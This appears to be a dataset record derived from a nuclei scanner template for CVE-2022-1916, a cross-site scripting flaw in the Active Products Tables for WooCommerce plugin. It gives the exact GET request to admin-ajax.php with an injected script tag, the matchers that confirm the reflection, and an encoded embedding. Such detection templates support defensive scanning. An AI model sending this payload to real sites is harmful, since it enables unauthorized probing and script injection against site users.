# Slot: 37cbeddcfc0ab544
## Domain
security/nuclei/medium

## Invariant
WordPress Active Products Tables for WooCommerce <1.0.5 - Cross-Site Scripting

## Context
tags: cve, cve2022, wordpress, wp-plugin, xss, wpscan, wp, pluginus, vkev, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2022/CVE-2022-1916.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-admin/admin-ajax.php?action=woot_get_smth&what={%22call_action%22:%22x%22,%22more_data%22:%22\\u003cscript%3Ealert(document.domain)\\u003c/script%3E%22}']

## Gate
- word part=body values=['<script>alert(document.domain)</script>'] cond=or
- word part=body values=['woot-content-in-popup', 'woot-system', 'woot-table'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
7ukI8RH++xP5Bg75DwPz8gcM9wIMAALr6ggE7vnFA/ULAhn8+wH6EwwF9AgH9gL8+wcN/QYKAfgLAPUSCATFIP4Z+PL4CP75ERgYFgPvBPEBDvvvBvv9CxsE7Oof8unrFfX8f+8O8ewJ+d/5BgUCAQ/j+fL1Bw37CPYZB/8JEBoFGAsICg8N+PoOGQHvDg/k7yD4Eff/ACL8B+AVDv38+g/77Tv3yAMIB/YA/fzw+wECEQcFAAH1Agn59fkKHvvk3AkICPT6EeYb+P0M9wP7+wf2+QcE8+sO4h8MDesF/Ibz+wrp7gPy7xIWBu/r/BEf4PcH+/D8/BULJwL9/hEIBt4TDPv5Ag35Df7mEvn8//cCEv4BFQ/59vnp8wb48gEK+Q3hL/jnJQj1CAzhAgAR+PwKEQQGAu0YB//u3e8T+Kn7FBjq/wje8/r7FvsJBAoX8Qn98/s6HAHu/goIEu0CKg0CDAMDBvDzBub3+OwM+gYDEv339/v7CvT4AgEAABf+

## Metadata
- source: marked
- severity: medium
